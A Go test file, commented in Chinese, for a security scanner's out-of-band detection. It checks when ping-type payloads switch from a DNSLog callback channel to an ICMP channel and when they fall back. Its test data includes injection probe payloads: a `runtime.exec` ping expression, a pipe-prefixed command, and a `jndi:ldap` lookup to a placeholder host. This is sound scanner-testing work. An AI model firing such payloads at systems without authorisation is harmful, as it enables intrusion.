package scanVuln

// dnslogIcmp_test.go —— 节点侧 ICMP 反连通道的通道选择与回退护栏（2026-10-08）
//
// 背景：节点此前只用 DNSLog 通道（IcmpUrl/IcmpRoot 是死字段），但 payload 清单里有 ping 类
// 载荷（GUI 默认自定义载荷含 `${runtime.exec('ping TestSecScan')}`），那类载荷的语义应落在
// 平台 ICMP 通道（ICMP 根域 + ICMP 应答 IP + ICMP 记录表）。
//
// 三条必须同时成立的换通道条件（任一不成立就保持 DNSLog 通道）：
//   ① 载荷是 ping/icmp 类；② 拿得到 ICMP 模板；③ 该根域确实被反连平台服务。
// 本文件钉住 ①②③ 与"ICMP 不可用时必须回退、绝不丢检测"。

import (
	"errors"
	"testing"
	"time"

	conf "github.com/TestSecScanClient/confType"
)

// stubDnsLogLookup 替换 DNS 解析函数并清空 ICMP 根域探测缓存（避免用例间串味）。
func stubDnsLogLookup(t *testing.T, fn func(string) ([]string, error)) {
	t.Helper()
	saved := dnsLogLookupIPFn
	dnsLogLookupIPFn = fn
	resetIcmpRootProbe()
	t.Cleanup(func() {
		dnsLogLookupIPFn = saved
		resetIcmpRootProbe()
	})
}

// resetIcmpRootProbe 清空"根域是否被平台服务"的探测缓存
func resetIcmpRootProbe() {
	icmpRootProbeMu.Lock()
	icmpRootProbeFor, icmpRootProbeAt, icmpRootProbeOK = "", time.Time{}, false
	icmpRootProbeMu.Unlock()
}

func TestIcmpRootDomainOf(t *testing.T) {
	// ① IcmpUrl（平台注册返回，最精确）优先
	if got := icmpRootDomainOf(conf.DnsLogPluginConfig{
		IcmpUrl: "qwerty*.icmp.secscan.cn", IcmpRoot: "other.example.com",
	}); got != "icmp.secscan.cn" {
		t.Fatalf("IcmpUrl 应优先，实际 %q", got)
	}
	// ② IcmpUrl 空 → 控制器下发的内置根域（纯内网唯一来源）
	if got := icmpRootDomainOf(conf.DnsLogPluginConfig{IcmpRoot: "icmp.secscan.cn"}); got != "icmp.secscan.cn" {
		t.Fatalf("应回退 IcmpRoot，实际 %q", got)
	}
	// ③ 全空 → 空串
	if got := icmpRootDomainOf(conf.DnsLogPluginConfig{}); got != "" {
		t.Fatalf("全空应返回空串，实际 %q", got)
	}
	// ④ 带 * 的模板 → 星号后的根域
	if got := icmpStarFromRoot(conf.DnsLogPluginConfig{IcmpRoot: "icmp.secscan.cn"}); got != "*.icmp.secscan.cn" {
		t.Fatalf("icmpStarFromRoot 应为 *.icmp.secscan.cn，实际 %q", got)
	}
}

func TestIsIcmpDnsLogPayload(t *testing.T) {
	yes := []string{
		"${runtime.exec('ping TestSecScan')}",
		"ping -c 1 TestSecScan",
		"PING TestSecScan",
		"|icmp TestSecScan",
	}
	for _, s := range yes {
		if !isIcmpDnsLogPayload(s) {
			t.Errorf("%q 应判为 ICMP/ping 类载荷", s)
		}
	}
	no := []string{
		"${jndi:ldap://TestSecScan/index}",
		"http://TestSecScan",
		"ftp://TestSecScan",
		"TestSecScan",
		"",
	}
	for _, s := range no {
		if isIcmpDnsLogPayload(s) {
			t.Errorf("%q 不应判为 ICMP/ping 类载荷（保持 DNSLog 通道）", s)
		}
	}
}

func TestDnslogHostForPayloadChannelChoice(t *testing.T) {
	pingTpl := "${runtime.exec('ping TestSecScan')}"
	cfg := conf.DnsLogPluginConfig{DnslogRoot: "dns.secscan.cn", IcmpRoot: "icmp.secscan.cn"}

	// ① ping 类载荷 + ICMP 根域被平台服务 → 换用 ICMP 通道
	stubDnsLogLookup(t, func(string) ([]string, error) { return []string{"1.2.3.4"}, nil })
	if got := dnslogHostForPayload(pingTpl, "*.dns.secscan.cn", cfg); got != "*.icmp.secscan.cn" {
		t.Fatalf("ping 载荷应换用 ICMP 模板，实际 %q", got)
	}

	// ② ping 类载荷 + ICMP 根域**不被平台服务** → 必须回退 DNSLog 通道（否则整条漏检）
	stubDnsLogLookup(t, func(string) ([]string, error) { return nil, errors.New("no such host") })
	if got := dnslogHostForPayload(pingTpl, "asedfg*.dns.secscan.cn", cfg); got != "asedfg*.dns.secscan.cn" {
		t.Fatalf("ICMP 根域不可用时必须回退 DNSLog 模板，实际 %q", got)
	}

	// ③ 非 ping 载荷 → 永不换通道（即便 ICMP 根域可用）
	stubDnsLogLookup(t, func(string) ([]string, error) { return []string{"1.2.3.4"}, nil })
	if got := dnslogHostForPayload("${jndi:ldap://TestSecScan/index}", "*.dns.secscan.cn", cfg); got != "*.dns.secscan.cn" {
		t.Fatalf("非 ping 载荷应保持 DNSLog 模板，实际 %q", got)
	}

	// ④ 没配 ICMP 根域（在线注册也没拿到）→ 回退
	if got := dnslogHostForPayload(pingTpl, "*.dns.secscan.cn", conf.DnsLogPluginConfig{DnslogRoot: "dns.secscan.cn"}); got != "*.dns.secscan.cn" {
		t.Fatalf("无 ICMP 根域时应回退 DNSLog 模板，实际 %q", got)
	}

	// ⑤ 平台注册的 IcmpUrl 优先（在线模式带归属前缀）
	cfg2 := conf.DnsLogPluginConfig{IcmpUrl: "qwerty*.icmp.secscan.cn", IcmpRoot: "icmp.secscan.cn"}
	stubDnsLogLookup(t, func(string) ([]string, error) { return []string{"1.2.3.4"}, nil })
	if got := dnslogHostForPayload(pingTpl, "*.dns.secscan.cn", cfg2); got != "qwerty*.icmp.secscan.cn" {
		t.Fatalf("应优先使用平台注册的 IcmpUrl，实际 %q", got)
	}
}

// TestIcmpRootUsableCachesResult 探测结果按根域缓存（避免每包一次 DNS 查询），根域变化后重探。
func TestIcmpRootUsableCachesResult(t *testing.T) {
	calls := 0
	stubDnsLogLookup(t, func(string) ([]string, error) { calls++; return []string{"1.2.3.4"}, nil })
	if !icmpRootUsable("icmp.secscan.cn") || !icmpRootUsable("icmp.secscan.cn") {
		t.Fatal("根域应判定为可用")
	}
	if calls != 1 {
		t.Fatalf("同根域应只探测一次，实际 %d 次", calls)
	}
	// 换根域 → 重探
	_ = icmpRootUsable("icmp2.example.com")
	if calls != 2 {
		t.Fatalf("根域变化后应重探，实际 %d 次", calls)
	}
}
